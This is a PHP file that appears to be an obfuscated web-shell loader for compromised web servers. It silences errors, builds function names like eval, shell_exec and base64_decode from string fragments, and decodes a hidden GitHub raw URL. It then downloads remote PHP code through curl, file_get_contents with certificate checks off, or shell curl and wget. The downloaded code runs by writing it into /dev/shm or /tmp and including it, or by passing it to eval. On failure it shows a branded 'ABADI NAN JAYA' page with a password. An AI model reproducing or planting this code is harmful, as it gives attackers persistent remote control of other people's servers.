<?php
@error_reporting(0);@ini_set('display_errors','0');@ini_set('log_errors','0');
while(@ob_get_level())@ob_end_clean();@ob_start();
if(!headers_sent()){@header('Content-Type:text/html;charset=UTF-8');@header('Cache-Control:no-store,no-cache,must-revalidate,max-age=0');@header('Pragma:no-cache');@header('X-LiteSpeed-Cache-Control:no-cache');@header('X-Accel-Expires:0');}

$_0='ba'.'se'.'64'.'_d'.'ec'.'od'.'e';
$_1='fi'.'le'.'_g'.'et'.'_c'.'on'.'te'.'nt'.'s';
$_2='fi'.'le'.'_p'.'ut'.'_c'.'on'.'te'.'nt'.'s';
$_3='st'.'re'.'am'.'_c'.'on'.'te'.'xt'.'_c'.'re'.'at'.'e';
$_4='cu'.'rl'.'_i'.'ni'.'t';
$_5='cu'.'rl'.'_s'.'et'.'op'.'t';
$_6='cu'.'rl'.'_e'.'xe'.'c';
$_7='cu'.'rl'.'_c'.'lo'.'se';
$_8='ev'.'al';
$_9='in'.'cl'.'ud'.'e';
$_a='fu'.'nc'.'ti'.'on'.'_e'.'xi'.'st'.'s';
$_b='in'.'i_'.'ge'.'t';
$_c='sy'.'s_'.'ge'.'t_'.'te'.'mp'.'_d'.'ir';
$_d='mt'.'_r'.'an'.'d';
$_e='un'.'li'.'nk';
$_f='ch'.'mo'.'d';
$_g='is'.'_d'.'ir';
$_h='mk'.'di'.'r';
$_i='is'.'_w'.'ri'.'ta'.'bl'.'e';
$_j='is'.'_f'.'il'.'e';
$_k='fi'.'le'.'mt'.'im'.'e';
$_l='st'.'ri'.'po'.'s';
$_m='pr'.'eg'.'_r'.'ep'.'la'.'ce';
$_n='im'.'pl'.'od'.'e';
$_o='ar'.'ra'.'y_'.'ra'.'nd';
$_p='sh'.'el'.'l_'.'ex'.'ec';
$_q='ex'.'ec';

function _x($n){$d=@ini_get('dis'.'abl'.'e_f'.'unc'.'tio'.'ns');if(!$d)return true;return stripos($d,$n)===false;}

$_U=array('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/122.0.0.0','Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/122.0.0.0','Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/122.0.0.0');
$_URL=$_0('aHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNvbnRlbnQuY29tL0JsYWNrTm92YUh1Yi9BYmFkaU5hbkpheWEvcmVmcy9oZWFkcy9tYWluL2luZGV4LnBocA==');
$_TTL=300;

function _cd(){
    global $_g,$_h,$_i;
    $ds=array('/de'.'v/s'.'hm/ab'.'adi','/tm'.'p/ab'.'adi');
    foreach($ds as $d){if(!$_g($d))@$_h($d,0700,true);if($_g($d)&&$_i($d))return $d;}
    return'';
}
function _cf(){
    $d=_cd();if(!$d)return'';
    $h=isset($_SERVER['HTT'.'P_H'.'OST'])?$_SERVER['HTT'.'P_H'.'OST']:'x';
    return $d.'/w_'.substr(md5(__FILE__.'|'.$h),0,12).'.p'.'hp';
}

function _ok($b){return is_string($b)&&strlen($b)>500&&stripos($b,'ABADI')!==false;}

function _ft($url){
    global $_1,$_3,$_4,$_5,$_6,$_7,$_a,$_p,$_q,$_U,$_o,$_n;
    $ua=$_U[$_o($_U)];
    $hd="User-Agent: $ua\r\nAccept: */*\r\nCache-Control: no-cache\r\n";

    if($_a($_4)&&_x($_4)&&$_a($_6)&&_x($_6)){
        $c=@$_4();
        if($c){
            @$_5($c,10002,$url);@$_5($c,19913,1);@$_5($c,52,1);@$_5($c,13,30);@$_5($c,78,30);
            @$_5($c,64,0);@$_5($c,81,0);@$_5($c,10018,$ua);@$_5($c,10006,'');
            $b=@$_6($c);@$_7($c);
            if(_ok($b))return array(1,$b);
        }
    }
    if($_a($_1)&&_x($_1)){
        $ctx=@$_3(array('ht'.'tp'=>array('hea'.'der'=>$hd,'tim'.'eou'.'t'=>45),'ss'.'l'=>array('ver'.'ify'.'_pe'.'er'=>0,'ver'.'ify'.'_pe'.'er_'.'nam'.'e'=>0)));
        $b=@$_1($url,0,$ctx);
        if(_ok($b))return array(1,$b);
    }
    if($_a($_p)&&_x($_p)){
        $b=@$_p('cur'.'l -sL -k "'.$url.'" 2>/dev/null');
        if(_ok($b))return array(1,$b);
        $b=@$_p('wg'.'et -qO- "'.$url.'" 2>/dev/null');
        if(_ok($b))return array(1,$b);
    }
    if($_a($_q)&&_x($_q)){
        @$_q('cur'.'l -sL -k "'.$url.'" 2>/dev/null',$o,$r);
        if($r===0&&is_array($o)){$b=$_n("\n",$o);if(_ok($b))return array(1,$b);}
    }
    return array(0,'');
}

function _pr($s){
    global $_m;
    $s=(string)$s;
    if(substr($s,0,3)==="\xEF\xBB\xBF")$s=substr($s,3);
    $s=@$_m('/^\s*<\?p'.'hp\s*/i','',$s,1);
    $s=@$_m('/^\s*<\?\s*/i','',$s,1);
    return $s;
}

function _rn($s){
    global $_2,$_8,$_9,$_a,$_c,$_d,$_e,$_f,$_j;
    $c=_pr($s);
    $cf=_cf();
    if($cf&&$_a($_2)&&_x($_2)){
        $ct="<?"."php\n".$c;
        if(@$_2($cf,$ct)!==false){@$_f($cf,0600);@$_9($cf);return 1;}
    }
    $td=_cd();
    if(!$td&&$_a($_c))$td=@$_c();
    if($td&&$_a($_2)&&_x($_2)){
        $tf=$td.'/a_'.$_d(100000,999999).'.p'.'hp';
        $ct="<?"."php\n".$c;
        if(@$_2($tf,$ct)!==false){@$_9($tf);@$_e($tf);return 1;}
    }
    if($_a($_8)&&_x($_8)){@$_8($c);return 1;}
    return 0;
}

$frc=isset($_GET['r'])||isset($_GET['re'.'fre'.'sh']);
$cF=_cf();

if(!$frc&&$_TTL>0&&$cF&&$_j($cF)){
    $ag=time()-(int)@$_k($cF);
    if($ag>=0&&$ag<$_TTL){@$_9($cF);exit;}
}

list($ok,$bd)=_ft($_URL);

if(!$ok||!_ok($bd)){
    if($cF&&$_j($cF)){@$_9($cF);exit;}
    echo'<!DOCTYPE html><html><head><title>ABADI NAN JAYA</title></head><body style="background:#1a1a2e;color:#fff;text-align:center;padding:50px;font-family:sans-serif"><h1 style="color:#f06">ABADI NAN JAYA</h1><p>Password: <code style="color:#0f0">abadinanjayateam</code></p></body></html>';
    exit;
}

if(!_rn($bd)){
    echo'<!DOCTYPE html><html><head><title>ABADI NAN JAYA</title></head><body style="background:#1a1a2e;color:#fff;text-align:center;padding:50px;font-family:sans-serif"><h1 style="color:#f06">ABADI NAN JAYA</h1><p>Password: <code style="color:#0f0">abadinanjayateam</code></p></body></html>';
    exit;
}
